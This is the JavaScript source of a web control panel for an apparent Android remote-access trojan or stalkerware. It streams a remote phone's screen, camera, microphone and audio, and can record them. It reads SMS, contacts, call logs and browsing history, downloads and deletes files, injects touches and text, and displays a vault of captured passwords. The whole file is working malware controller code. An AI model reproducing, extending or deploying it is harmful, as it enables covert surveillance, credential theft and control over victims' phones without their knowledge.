'use strict';

const $  = s => document.querySelector(s);
const el = (t, c) => { const n = document.createElement(t); if (c) n.className = c; return n; };

let ws = null;
let key = sessionStorage.getItem('pk') || '';
let devices = [];
let current = null;
let pending = new Map();
let rid = 0;

let scrTimer = null, camTimer = null;
let streams = { screen: false, cam: false, mic: false, snd: false };
let camFront = true;

/* ---------------- socket ---------------- */

function wsUrl() {
  const p = location.protocol === 'https:' ? 'wss:' : 'ws:';
  return `${p}//${location.host}/ws?key=${encodeURIComponent(key)}`;
}

function connect() {
  if (ws) { try { ws.close(); } catch (_) {} }
  ws = new WebSocket(wsUrl());
  ws.binaryType = 'arraybuffer';

  ws.onopen = () => {
    ws.send(JSON.stringify({ type: 'hello', role: 'admin', key }));
    setStatus('connected', true);
  };

  ws.onclose = () => {
    setStatus('reconnecting…', false);
    setTimeout(connect, 2500);
  };

  ws.onmessage = ev => {
    if (typeof ev.data === 'string') return route(JSON.parse(ev.data));
    onBin(new Uint8Array(ev.data));
  };
}

function route(m) {
  if (m.type === 'devices') return renderDevices(m.list);
  if (m.type === 'status') {
    const d = devices.find(x => x.id === m.id);
    if (d) d.online = m.online;
    return renderDevices(devices);
  }
  if (m.type === 'res') {
    const cb = pending.get(m.id);
    if (cb) { pending.delete(m.id); cb(m); }
  }
  if (m.type === 'denied') {
    sessionStorage.removeItem('pk');
    location.reload();
  }
}

function cmd(name, args, timeout = 20000) {
  return new Promise(resolve => {
    if (!current) return resolve({ ok: false, err: 'no device' });
    const id = String(++rid);
    pending.set(id, resolve);
    ws.send(JSON.stringify({ type: 'cmd', id, device: current, cmd: name, ...(args || {}) }));
    setTimeout(() => {
      if (pending.has(id)) { pending.delete(id); resolve({ ok: false, err: 'timeout' }); }
    }, timeout);
  });
}

/* ---------------- binary frames ---------------- */

const scrCv = () => $('#scrCv');
const camCv = () => $('#camCv');

function onBin(u8) {
  const type = String.fromCharCode(u8[0]);
  const body = u8.subarray(5);

  if (type === 'S') return drawJpeg(body, scrCv());
  if (type === 'C') return drawJpeg(body, camCv());
  if (type === 'M') return feedAudio(body, 'mic');
  if (type === 'P') return feedAudio(body, 'snd');
}

function drawJpeg(bytes, cv) {
  if (!cv) return;
  const blob = new Blob([bytes], { type: 'image/jpeg' });
  const url = URL.createObjectURL(blob);
  const img = new Image();
  img.onload = () => {
    if (cv.width !== img.naturalWidth) {
      cv.width = img.naturalWidth;
      cv.height = img.naturalHeight;
    }
    cv.getContext('2d').drawImage(img, 0, 0);
    URL.revokeObjectURL(url);
  };
  img.src = url;
}

/* ---------------- audio engine ---------------- */

let actx = null, micGain = null, sndGain = null;
let micDest = null, sndDest = null;
let micStream = null, sndStream = null;
let playAt = 0;

function audioInit() {
  if (actx) return;
  actx = new (window.AudioContext || window.webkitAudioContext)({ sampleRate: 16000 });
  micGain = actx.createGain();
  sndGain = actx.createGain();
  micDest = actx.createMediaStreamDestination();
  sndDest = actx.createMediaStreamDestination();
  micGain.connect(actx.destination); micGain.connect(micDest);
  sndGain.connect(actx.destination); sndGain.connect(sndDest);
  micStream = micDest.stream;
  sndStream = sndDest.stream;
  playAt = actx.currentTime;
}

function feedAudio(bytes, kind) {
  audioInit();
  if (actx.state === 'suspended') actx.resume();

  const n = bytes.length >> 1;
  if (!n) return;

  const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  const f32 = new Float32Array(n);
  for (let i = 0; i < n; i++) f32[i] = dv.getInt16(i * 2, true) / 32768;

  const buf = actx.createBuffer(1, n, 16000);
  buf.copyToChannel(f32, 0);

  const src = actx.createBufferSource();
  src.buffer = buf;
  src.connect(kind === 'snd' ? sndGain : micGain);

  const now = actx.currentTime;
  if (playAt < now) playAt = now;
  src.start(playAt);
  playAt += buf.duration;
}

/* ---------------- recorder ---------------- */

let rec = null, recChunks = [], recKind = '';

function startRec(kind, cv) {
  const src = new MediaStream();
  if (cv) src.addTrack(cv.captureStream(12).getVideoTracks()[0]);

  const a = kind === 'mic' ? micStream : sndStream;
  if (a) a.getAudioTracks().forEach(t => src.addTrack(t));

  if (!src.getTracks().length) return toast('Nothing to record');

  const mime = MediaRecorder.isTypeSupported('video/webm;codecs=vp9,opus')
    ? 'video/webm;codecs=vp9,opus'
    : 'video/webm';

  recChunks = [];
  rec = new MediaRecorder(src, { mimeType: mime });
  recKind = kind;
  rec.ondataavailable = e => e.data.size && recChunks.push(e.data);
  rec.onstop = () => {
    const blob = new Blob(recChunks, { type: 'video/webm' });
    const url = URL.createObjectURL(blob);
    const a2 = el('a');
    a2.href = url;
    a2.download = `phcpw_${recKind}_${Date.now()}.webm`;
    a2.click();
    setTimeout(() => URL.revokeObjectURL(url), 8000);
    toast('Saved');
  };
  rec.start(1000);
  toast('Recording…');
}

function stopRec() {
  if (rec && rec.state !== 'inactive') rec.stop();
  rec = null;
}

/* ---------------- views ---------------- */

function setStatus(txt, on) {
  const s = $('#status');
  s.textContent = txt;
  s.classList.toggle('on', !!on);
}

function renderDevices(list) {
  devices = list || [];
  const g = $('#devGrid');
  g.innerHTML = '';
  $('#devEmpty').classList.toggle('hidden', devices.length > 0);

  for (const d of devices) {
    const c = el('div', 'dev ' + (d.online ? 'on' : 'off'));
    const dot = el('div', 'dot');
    const m = el('div', 'm');
    const s = el('div', 's');

    m.textContent = (d.info && d.info.model) || d.id;
    s.textContent = `Android ${(d.info && d.info.android) || '?'} · ${(d.info && d.info.batt) || '?'}%`;

    c.append(dot, m, s);
    c.onclick = () => openDevice(d.id);
    g.append(c);
  }
}

function openDevice(id) {
  current = id;
  $('#devices').classList.add('hidden');
  $('#panel').classList.remove('hidden');
  $('#back').classList.remove('hidden');
  ws.send(JSON.stringify({ type: 'sub', id }));
  buildTabs();
  tab('overview');
}

function goBack() {
  stopAllStreams();
  current = null;
  $('#panel').classList.add('hidden');
  $('#devices').classList.remove('hidden');
  $('#back').classList.add('hidden');
}

const TABS = [
  ['overview', 'Overview'], ['screen', 'Screen'], ['cam', 'Camera'],
  ['mic', 'Microphone'], ['files', 'Files'], ['contacts', 'Contacts'],
  ['calls', 'Call log'], ['sms', 'SMS'], ['history', 'History'],
  ['vault', 'Passwords'], ['perms', 'Permissions']
];

function buildTabs() {
  const t = $('#tabs');
  t.innerHTML = '';
  for (const [k, label] of TABS) {
    const b = el('button', 'tab');
    b.textContent = label;
    b.dataset.k = k;
    b.onclick = () => tab(k);
    t.append(b);
  }
}

function tab(k) {
  stopAllStreams();
  document.querySelectorAll('.tab').forEach(x => x.classList.toggle('act', x.dataset.k === k));
  const body = $('#body');
  body.innerHTML = '';

  const tpl = { overview: 'tplOverview', screen: 'tplScreen', cam: 'tplCam',
    mic: 'tplMic', files: 'tplFiles', contacts: 'tplText', calls: 'tplText',
    sms: 'tplText', history: 'tplText', vault: 'tplVault', perms: 'tplPerms' }[k];

  body.append($('#' + tpl).content.cloneNode(true));

  ({ overview, screen, cam, mic, files, contacts, calls, sms, history, vault, perms })[k]();
}

/* ---------------- overview ---------------- */

async function overview() {
  const r = await cmd('info');
  const box = $('#ovCards');
  box.innerHTML = '';
  const info = (r && r.data) || {};
  for (const [k, v] of Object.entries(info)) {
    const c = el('div', 'card');
    const b = el('b'); b.textContent = k;
    const p = el('div'); p.textContent = v;
    c.append(b, p);
    box.append(c);
  }
  document.querySelectorAll('[data-act]').forEach(b => {
    b.onclick = () => quickAct(b.dataset.act);
  });
}

async function quickAct(a) {
  const [base, arg] = a.split('_');
  switch (base) {
    case 'lock': case 'unlock': case 'mute': case 'unmute':
    case 'vibrate': case 'restart':
      await cmd(a); toast(a); break;
    case 'torch':
      await cmd('torch', { on: arg === 'on' }); toast('torch ' + arg); break;
    case 'wallpaper':
      await cmd('wallpaper'); toast('wallpaper changed'); break;
    case 'toast':
      ask('Toast text', async v => { await cmd('toast', { text: v }); }); break;
    case 'clip':
      ask('Clipboard text', async v => { await cmd('clip', { text: v }); }); break;
    case 'speak':
      ask('Speak text', async v => { await cmd('speak', { text: v }); }); break;
    case 'url':
      ask('URL', async v => { await cmd('url', { url: v }); }); break;
    case 'app':
      ask('Package name', async v => { await cmd('app', { pkg: v }); }); break;
  }
}

/* ---------------- screen ---------------- */

function screen() {
  cmd('screen_start');
  streams.screen = true;

  const cv = $('#scrCv');
  const ctx = cv.getContext('2d');
  let down = false, sx = 0, sy = 0, st = 0, moved = false;

  const norm = e => {
    const r = cv.getBoundingClientRect();
    return { x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height };
  };

  cv.onpointerdown = e => {
    e.preventDefault();
    down = true; moved = false;
    const p = norm(e); sx = p.x; sy = p.y; st = Date.now();
    cv.setPointerCapture(e.pointerId);
  };
  cv.onpointermove = e => {
    if (!down) return;
    const p = norm(e);
    if (Math.abs(p.x - sx) > .02 || Math.abs(p.y - sy) > .02) moved = true;
  };
  cv.onpointerup = e => {
    if (!down) return;
    down = false;
    const p = norm(e);
    const dt = Date.now() - st;
    if (!moved || dt < 120) cmd('screen_tap', { x: p.x, y: p.y });
    else cmd('screen_swipe', { x1: sx, y1: sy, x2: p.x, y2: p.y, ms: Math.min(600, Math.max(120, dt)) });
  };

  document.querySelectorAll('[data-k]').forEach(b => {
    b.onclick = () => cmd('screen_key', { k: b.dataset.k });
  });

  $('#scrSend').onclick = () => {
    const i = $('#scrTxt');
    if (i.value) { cmd('screen_text', { text: i.value }); i.value = ''; }
  };
  $('#scrTxt').onkeydown = e => { if (e.key === 'Enter') $('#scrSend').click(); };

  $('#scrSound').onclick = async e => {
    audioInit();
    if (streams.snd) { await cmd('snd_stop'); streams.snd = false; e.target.classList.remove('on'); }
    else { await cmd('snd_start'); streams.snd = true; e.target.classList.add('on'); }
  };

  $('#scrRec').onclick = () => startRec('screen', cv);
  $('#scrStop').onclick = () => { stopRec(); cmd('screen_stop'); streams.screen = false; };
}

/* ---------------- camera ---------------- */

function cam() {
  cmd('cam_start', { front: true });
  streams.cam = true;
  camFront = true;

  $('#camFront').onclick = () => { camFront = true; cmd('cam_flip', { front: true }); };
  $('#camBack').onclick = () => { camFront = false; cmd('cam_flip', { front: false }); };

  $('#camMic').onclick = async e => {
    audioInit();
    if (streams.mic) { await cmd('mic_stop'); streams.mic = false; e.target.classList.remove('on'); }
    else { await cmd('mic_start'); streams.mic = true; e.target.classList.add('on'); }
  };

  $('#camRec').onclick = () => startRec('cam', $('#camCv'));
  $('#camStop').onclick = () => { stopRec(); cmd('cam_stop'); streams.cam = false; };
}

/* ---------------- mic ---------------- */

function mic() {
  $('#micLive').onclick = async e => {
    audioInit();
    if (streams.mic) { await cmd('mic_stop'); streams.mic = false; e.target.classList.remove('on'); }
    else { await cmd('mic_start'); streams.mic = true; e.target.classList.add('on'); }
  };

  $('#micTalk').onclick = () => toast('Talk uses device speaker — play mic on the phone');

  $('#micRec').onclick = () => {
    audioInit();
    startRec('mic', null);
  };
  $('#micStop').onclick = () => { stopRec(); cmd('mic_stop'); streams.mic = false; };
}

/* ---------------- files ---------------- */

let curPath = '';

function b64(s) {
  return btoa(unescape(encodeURIComponent(s)))
    .replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

function fmt(n) {
  if (n < 1024) return n + ' B';
  if (n < 1048576) return (n / 1024).toFixed(0) + ' KB';
  if (n < 1073741824) return (n / 1048576).toFixed(1) + ' MB';
  return (n / 1073741824).toFixed(2) + ' GB';
}

async function files() {
  $('#fUp').onclick = () => loadDir(upPath);
  $('#fMk').onclick = () => ask('Folder name', v => cmd('file_mkdir', { path: b64(curPath), name: v }).then(redraw));
  $('#fInput').onchange = e => upload([...e.target.files]);

  loadDir('');
}

let upPath = '';

async function loadDir(p) {
  const r = await cmd('file_list', { path: b64(p) });
  if (!r || !r.ok) return toast('Cannot open');

  curPath = r.path;
  upPath = r.up || '';
  $('#fPath').textContent = curPath;

  const box = $('#fList');
  box.innerHTML = '';

  if (!r.items || !r.items.length) {
    const d = el('div', 'item');
    d.innerHTML = '<div class="nm dim">empty folder</div>';
    box.append(d);
    return;
  }

  for (const it of r.items) {
    const row = el('div', 'item');
    const ic = el('div', 'ic');
    ic.textContent = it.d ? '📁' : (it.i ? '🖼' : (it.v ? '🎬' : (it.a ? '🎵' : '📄')));
    const nm = el('div', 'nm'); nm.textContent = it.n;
    const sz = el('div', 'sz'); sz.textContent = it.d ? '' : fmt(it.s);
    const go = el('div', 'go'); go.textContent = it.d ? '›' : '⋮';

    row.append(ic, nm, sz, go);
    row.onclick = () => it.d ? loadDir(it.p) : fileMenu(it);
    box.append(row);
  }
}

function redraw() { loadDir(curPath); }

function fileMenu(it) {
  const wrap = el('div', 'list');
  wrap.style.marginTop = '10px';

  const add = (label, fn, cls) => {
    const r = el('div', 'item');
    const n = el('div', 'nm ' + (cls || ''));
    n.textContent = label;
    r.append(n);
    r.onclick = () => { wrap.remove(); fn(); };
    wrap.append(r);
  };

  if (it.i || it.v || it.a) add('Open', () => preview(it));
  add('Download', () => download(it));
  add('Rename', () => ask('New name', v => cmd('file_rename', { path: it.p, name: v }).then(redraw)));
  add('Copy here', () => cmd('file_copy', { path: it.p, dest: b64(curPath) }).then(redraw));
  add('Move to…', () => ask('Destination path', v => cmd('file_move', { path: it.p, dest: b64(v) }).then(redraw)));
  add('Zip', () => cmd('file_zip', { path: it.p }).then(() => { toast('zipped'); redraw(); }));
  add('Delete', () => {
    if (!confirm('Delete ' + it.n + ' ?')) return;
    cmd('file_delete', { path: it.p }).then(redraw);
  }, 'danger');

  $('#fList').append(wrap);
}

function download(it) {
  const u = `/api/dl?id=${encodeURIComponent(current)}&path=${encodeURIComponent(it.p)}&name=${encodeURIComponent(it.n)}&key=${encodeURIComponent(key)}`;
  const a = el('a');
  a.href = u;
  a.download = it.n;
  a.click();
  toast('Downloading ' + it.n);
}

function preview(it) {
  const u = `/api/dl?id=${encodeURIComponent(current)}&path=${encodeURIComponent(it.p)}&name=${encodeURIComponent(it.n)}&key=${encodeURIComponent(key)}&inline=1`;
  const w = window.open('', '_blank');
  if (!w) return toast('Popup blocked');
  if (it.i) w.document.write(`<body style="margin:0;background:#000"><img src="${u}" style="max-width:100%">`);
  else if (it.v) w.document.write(`<body style="margin:0;background:#000"><video src="${u}" controls autoplay style="max-width:100%">`);
  else w.document.write(`<body style="margin:0;background:#000"><audio src="${u}" controls autoplay>`);
}

async function upload(files) {
  for (const f of files) {
    toast('Uploading ' + f.name);
    const u = `/api/up?id=${encodeURIComponent(current)}&path=${encodeURIComponent(b64(curPath))}&name=${encodeURIComponent(f.name)}&key=${encodeURIComponent(key)}`;
    try {
      await fetch(u, { method: 'POST', body: f, headers: { 'Content-Type': 'application/octet-stream' } });
    } catch (_) { toast('Upload failed: ' + f.name); }
  }
  redraw();
}

/* ---------------- text panels ---------------- */

function contacts() { textPanel('contacts'); }
function calls()    { textPanel('calls'); }
function sms()      { textPanel('sms'); }
function history()  { textPanel('history'); }

async function textPanel(kind) {
  $('#tReload').onclick = () => textPanel(kind);
  $('#tSearch').oninput = e => {
    const q = e.target.value.toLowerCase();
    $('#tOut').querySelectorAll('mark').forEach(m => m.replaceWith(...m.childNodes));
    if (!q) return;
    const walk = document.createTreeWalker($('#tOut'), NodeFilter.SHOW_TEXT);
    const hits = [];
    while (walk.nextNode()) {
      if (walk.currentNode.nodeValue.toLowerCase().includes(q)) hits.push(walk.currentNode);
    }
    for (const n of hits) {
      const span = el('span');
      span.innerHTML = n.nodeValue.replace(new RegExp(`(${q})`, 'ig'), '<mark>$1</mark>');
      n.replaceWith(span);
    }
  };

  const r = await cmd(kind);
  $('#tOut').textContent = (r && r.text) || (r && r.err) || 'empty';
}

/* ---------------- vault ---------------- */

async function vault() {
  $('#vLoad').onclick = vault;
  $('#vClear').onclick = async () => {
    if (!confirm('Clear all saved credentials?')) return;
    await cmd('vault_clear');
    toast('cleared');
    vault();
  };

  const r = await cmd('vault');
  const box = $('#vOut');
  box.innerHTML = '';

  if (!r || !r.text || r.text.trim().length === 0) {
    box.innerHTML = '<p class="dim">Nothing captured yet.</p>';
    return;
  }

  const blocks = r.text.split('=====================================').filter(b => b.trim());

  for (const b of blocks) {
    const card = el('div', 'vcard');
    card.textContent = b.trim();
    box.append(card);
  }

  $('#vSearch').oninput = e => {
    const q = e.target.value.toLowerCase();
    box.querySelectorAll('.vcard').forEach(c => {
      c.style.display = c.textContent.toLowerCase().includes(q) ? '' : 'none';
    });
  };
}

/* ---------------- permissions ---------------- */

const SPECIAL = {
  overlay: 'overlay', notif: 'notif', acc: 'acc',
  usage: 'usage', battery: 'battery', admin: 'admin',
  storage: 'storage', dnd: 'dnd'
};

async function perms() {
  $('#pReload').onclick = perms;
  $('#pAll').onclick = async () => {
    await cmd('perm_wizard');
    toast('wizard opened on device');
  };

  const r = await cmd('perm_list');
  const box = $('#pList');
  box.innerHTML = '';

  for (const it of (r && r.items) || []) {
    const row = el('div', 'item');
    const ic = el('div', 'ic');
    ic.textContent = it.ok ? '✅' : '❌';
    const nm = el('div', 'nm');
    nm.textContent = it.name;
    row.append(ic, nm);

    if (!it.ok) {
      const b = el('button', 'btn');
      b.textContent = 'Request';
      b.onclick = async e => {
        e.stopPropagation();
        await cmd('perm_request', { perm: it.perm });
        toast('sent: ' + it.name);
      };
      row.append(b);
    }
    box.append(row);
  }
}

/* ---------------- misc ---------------- */

function stopAllStreams() {
  stopRec();
  if (streams.screen) { cmd('screen_stop'); streams.screen = false; }
  if (streams.cam)    { cmd('cam_stop');    streams.cam = false; }
  if (streams.mic)    { cmd('mic_stop');    streams.mic = false; }
  if (streams.snd)    { cmd('snd_stop');    streams.snd = false; }
}

let toastT = null;
function toast(msg) {
  const t = $('#toast');
  t.textContent = msg;
  t.classList.add('on');
  clearTimeout(toastT);
  toastT = setTimeout(() => t.classList.remove('on'), 2200);
}

let askCb = null;
function ask(title, cb) {
  $('#mTitle').textContent = title;
  $('#mInput').value = '';
  $('#modal').classList.remove('hidden');
  $('#mInput').focus();
  askCb = cb;
}

$('#mOk').onclick = () => {
  const v = $('#mInput').value.trim();
  $('#modal').classList.add('hidden');
  if (askCb && v) askCb(v);
  askCb = null;
};
$('#mNo').onclick = () => { $('#modal').classList.add('hidden'); askCb = null; };
$('#mInput').onkeydown = e => { if (e.key === 'Enter') $('#mOk').click(); };

/* ---------------- boot ---------------- */

$('#gateGo').onclick = () => {
  const k = $('#gateKey').value.trim();
  key = k;
  sessionStorage.setItem('pk', k);
  fetch('/api/devices?key=' + encodeURIComponent(k)).then(r => {
    if (r.status === 401) { $('#gateErr').textContent = 'Wrong key'; return; }
    $('#gate').classList.add('hidden');
    $('#bar').classList.remove('hidden');
    connect();
  }).catch(() => { $('#gateErr').textContent = 'Server unreachable'; });
};

$('#gateKey').onkeydown = e => { if (e.key === 'Enter') $('#gateGo').click(); };
$('#back').onclick = goBack;

if (key) {
  fetch('/api/devices?key=' + encodeURIComponent(key)).then(r => {
    if (r.status === 401) { sessionStorage.removeItem('pk'); return; }
    $('#gate').classList.add('hidden');
    $('#bar').classList.remove('hidden');
    connect();
  }).catch(() => {});
}